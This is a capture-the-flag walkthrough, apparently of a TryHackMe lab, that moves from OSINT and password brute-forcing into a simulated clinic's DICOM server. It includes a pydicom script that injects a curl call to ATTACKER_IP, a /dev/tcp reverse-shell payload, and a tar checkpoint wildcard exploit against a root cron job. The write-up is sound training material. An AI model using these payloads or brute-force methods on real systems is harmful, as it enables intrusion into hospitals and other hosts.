# SQ3 -  Doctors Orders

somebody is targeting the clinic. Use OSINT to find them.

`nmap -sS -p- aoc` - did not finish in over 6 minutes. Weird.

`sudo nmap -sS aoc`

```
PORT     STATE SERVICE
22/tcp   open  ssh
8080/tcp open  http-proxy
scanned in 6.84 seconds
```

`http://aoc:8080/` is a very chaotic webpage for the whole town and all of its needs

let's try to find some hidden stuff or atleast get some general overview with a little gobuster scan:

`gobuster dir -u http://aoc:8080 -w /usr/share/wordlists/dirb/common.txt -x php,js,txt,bak,php.bak,js.bak`

gobuster found 3 of the about 15 pages and no secrets

```
guestbook            (Status: 200) [Size: 6120]
library              (Status: 200) [Size: 6204]
weather              (Status: 200) [Size: 6198]
```

**/guestbook** is closed and contains no interesting info

**/library** has some searching mechanism - I tried SQLi, command injection, XSS, basic PHP injection, but it seems to hold. 

We can try later with burpsuite, but as there are no client-side checks (it all happens server-side), I don't think we will be successful

**/weather** - just weather

but I found **/handlehunter**, which will search for public profiles for a screen name - very interesting

I gathered some usernamess, mainly from:
A) the generous memberlist at **http://aoc:8080/towncryer/members**  
B) athlete list at **http://aoc:8080/trekkie/athletes**


there is also `/peakbook`, but we need login for that and there is no way to register


on the towncryer, there is an admin, so I tried SQLi but did not work

we also know that Penny likely reuses here passwords everywhere - could be our way of getting into peakbook

There is nothing to grasp, maybe bruteforcing some logins? That's my only usable idea


also, I am slowly getting the nmap scans done:


`sudo nmap -sS -p1-10000 aoc`

```
22/tcp   open  ssh
8080/tcp open  http-proxy

Nmap done: 1 IP address (1 host up) scanned in 38.23 seconds
```

`sudo nmap -sS -p10000-20000 aoc`

```
11112/tcp open  dicom

Nmap done: 1 IP address (1 host up) scanned in 249.40 seconds
```

very slow, but DICOM is something for doctors, which could be of use

`nmap -sC -sV -p11112 aoc`

```
PORT      STATE SERVICE VERSION
11112/tcp open  dicom
| dicom-ping: 
|   dicom: DICOM Service Provider discovered!
|_  config: Called AET check enabled
```

I was told by gemini to install dicom toolkit to work with this service:

at your own risk...

`sudo apt update && sudo apt install -y dcmtk`


`echoscu -v aoc 11112`        

```
I: Requesting Association
F: Association Rejected:
F: Result: Rejected Permanent, Source: Service User
F: Reason: Called AE Title Not Recognized
```

yeah we're cooked. I tried to input "clinic" into any of the possible fields but same error


`echoscu -v -aec CLINIC aoc 11112` - title not recognized

oh wait. Something clicked.

towncryer post:

by RidgeRunner_84 (Member)

```
Nobody knows the back paths round Clinic Road better than me these days. Quiet up that end after dark, peaceful even. You'd be amazed what you pick up just walking past the same windows every night. Some folk really should close their blinds.
```

trekkie activities of Ridge Runner:

multiple late night walks around the Medical Clinic

his motto: Always one step ahead.

#### **He is the HACKER!!!** 

he reuses a password as well, his occupation is: Independent contractor and his walks were very suspicious

"You see things if you stand still long enough."
sunday at 4:20 - "Down past the clinic again. Force of habit now."

yeah he is the hacker

he also really likes cherry pie (this is 99% a reference to twins peaks hehe)

"even named my old cabin dog after my fav dessert, #cherrypie,..."

I still think we should investigate the dicom service though, but now we know the likely hacker is RidgeRunner_84

the only person who is likely a medical proffessional I found was ivy_cycles - Ivy Sterling (commute to the clinic at morning multiple times)

we will try to bruteforce his password (which should be same across all sites)

hydra doesnt have response size filtering and is just worse than ffuf for our case, so ffuf it is (user.txt has just the username)

`ffuf -w user.txt:W1,/usr/share/wordlists/rockyou.txt:W2 -X POST -d "username=W1&password=W2" -H "Content-Type: application/x-www-form-urlencoded" -u http://aoc:8080/towncryer/login`

rockyou is big though, so let's try this:

`cat /usr/share/wordlists/rockyou.txt| grep "cherrypie" > cherrypie.txt`

all return 4541 response size, no indicators. same as full rockyou. hmmm.

let's try bruteforcing the peakbook website, which could also hold more important info.  

For the wordlist we will go a bit more professional and use a wordlist generator

Let's hope we gain some intel on how to get to the medical service (what the attacker used) by getting into ridge runner's accounts

I used cupp.py and gave it all info I could...

`hydra -l "RidgeRunner_84" -P ridge.txt 10.113.173.227 http-post-form "/peakbook:login=^USER^&password=^PASS^:F=Incorrect email/username or password" -s 8080`

well debug mode it is

`hydra -l "RidgeRunner_84" -P ridge.txt 10.113.173.227 http-post-form "/peakbook:login=^USER^&password=^PASS^:F=Incorrect email/username or password" -s 8080 -d -t1`

the biggest problem was having "/peakbook" instead of "/peakbook/", as the request got redirected there and like that no incorrect password message was shown, so hydra thought it found a password

the better approach is using a success condition

`hydra -l "RidgeRunner_84" -P ridge.txt 10.113.173.227 http-post-form "/peakbook/:login=^USER^&password=^PASS^:S=Logout" -s 8080`

I spent about 8 hours trying to get his password and don't have it yet.

...

I wrote a short script in notepad (all this was written manually with no autocomplete, just blood, sweat and tears molded into gold)


```
common_words = ["Cherry", "Pie", "Cherrypie", "Cobbles", "Runner", "Ridge", "Clinic", "Winter", "Trail", "Password", "Paws", "Cabin", "#Cherrypie", "Cherrypie", "CherryPie", "Cherry_pie", "CherryPie_", "Nightcap", "winter", "cherry", "cherrypie", "clinic", "#cherrypie", "cherrypie_"]


years = []

#for year in range(1,9):
#  years.append(str("0" + str(year)))

for year in range(26, 99):
  years.append(str(year))

for year in range(1970,2027):
  years.append(str(year))

passwords = []
for word in common_words:
  for year in years:
    passwords.append(str(word + year))

for p in passwords:
  print(p)
```
copied the output to a file called wordlist.txt and used it with hydra

`python3 passcript.py > wordlist.txt`

`echo 'RidgeRunner_84' > user.txt`

`hydra -L user.txt -P wordlist.txt aoc -s 8080 http-post-form "/peakbook/:login=^USER^&password=^PASS^:Incorrect email/username or password"`

```
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-09 10:29:35
```

password: Cherrypie1991

oh  
oh yeah
lets' F goo

```
note:

the alternative to writing this script would be using cewl to generate a wordlist from the towncryer forum posts

but it's output included so many unnecessary words, that the wordlist would have millions of words

Secondly, after manual (or AI assisted) filtering we would do capitalization

Finally, we would then use a year mangling tool like rsmangler or hashcat rules (best64.rule likely).
```

we now know attacker's name: Ben Dit (pun as usual)

In his messages with the doctor, we find the AE title

AE title: CCPACS7QK2XM4RT9

Local AE title: HAYWRD_XR1


with this we can connect to the dicom service (port 11112)

```
     application entity titles:

       -aet  --aetitle  [a]etitle: string
               set my calling AE title (default: ECHOSCU)

       -aec  --call  [a]etitle: string
               set called AE title of peer (default: ANY-SCP)
```

`echoscu -v -aet "HAYWRD_XR1" -aec "CCPACS7QK2XM4RT9"  aoc 11112`

```
I: Requesting Association
I: Association Accepted (Max Send PDV: 16372)
I: Sending Echo Request (MsgID 1)
I: Received Echo Response (Success)
I: Releasing Association
```

we need to somehow get command execution working though..


there is also `storescu`

```
[short excerpt from its manual]

storescu - DICOM storage (C-STORE) SCU

The application can be used to transmit DICOM images and other DICOM composite objects.
```

we can use `pydicom` to create a malicious .dcm file to upload.

we will try putting the payload inside the **ds.InstitutionName** meta-tag

the python script could look like this:

```python
"""credits to DeepSeek for the code"""
import pydicom
from pydicom.dataset import FileDataset, FileMetaDataset
from pydicom.uid import generate_uid, ExplicitVRLittleEndian

PAYLOAD = "x;curl -s http://ATTACKER_IP:8000/HIT;"

file_meta = FileMetaDataset()
file_meta.MediaStorageSOPClassUID = "1.2.840.10008.5.1.4.1.1.7"
file_meta.MediaStorageSOPInstanceUID = generate_uid()
file_meta.TransferSyntaxUID = ExplicitVRLittleEndian
file_meta.ImplementationClassUID = generate_uid()

ds = FileDataset("inj.dcm", {}, file_meta=file_meta, preamble=b"\0" * 128)
ds.SOPClassUID = file_meta.MediaStorageSOPClassUID
ds.SOPInstanceUID = file_meta.MediaStorageSOPInstanceUID
ds.StudyInstanceUID = generate_uid()
ds.SeriesInstanceUID = generate_uid()
ds.Modality = "OT"
ds.InstitutionName = PAYLOAD

ds.save_as("inj.dcm")
```

`storescu -aet "HAYWRD_XR1" -aec "CCPACS7QK2XM4RT9" aoc 11112 inj.dcm`

we get a response:

```bash
└─$ nc -lvnp 8000
listening on [any] 8000 ...
connect to [...] from (UNKNOWN) [10.112.182.108] 49958
GET /HIT HTTP/1.1
Host: ATTACKER:8000
User-Agent: curl/8.5.0
Accept: */*
```

this means the target actually executed the payload. Now we just put a reverseshell (bash -i from revshells.com) instead of a nonexistent /HIT and we should be golden

I tried many different payloads, but the one that finally worked was:

`f"a;bash -c 'bash -i>&/dev/tcp/ATTACKER_IP/7777<&1'&"`


orthanc@tryhackme-2404:/etc$ `cat cron.d/orthanc-backup`   
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh >/dev/null 2>&1

very interesting

orthanc@tryhackme-2404:/opt/cypher-imaging/bin$ `cat backup-archive.sh`

```bash
#\!/bin/bash
cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

I remember an insane tar exploit, I think we will use it here...

it's called checkpoints [you don't have to read this but it's short](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)

I explain it in full in THM_JR_Penetration_Tester/Operation_Coldstart.md (at about line 200)

```bash
cd /var/lib/orthanc/archive

# 1. Write the payload script (shell.sh)
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > shell.sh
chmod +x shell.sh

# 2. Create the "fake" option files (the second one executes our script)
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'

# 3. after the cronjob runs, execute this to get root shell
/tmp/rootbash -p
```


```bash
rootbash-5.2# id
uid=116(orthanc) gid=123(orthanc) euid=0(root) egid=0(root) groups=0(root),123(orthanc)
rootbash-5.2#
```

the escalation from user to root took me about 1hr (I was lucky I knew the tar exploit, yes), to get to user it was over 10 hours...
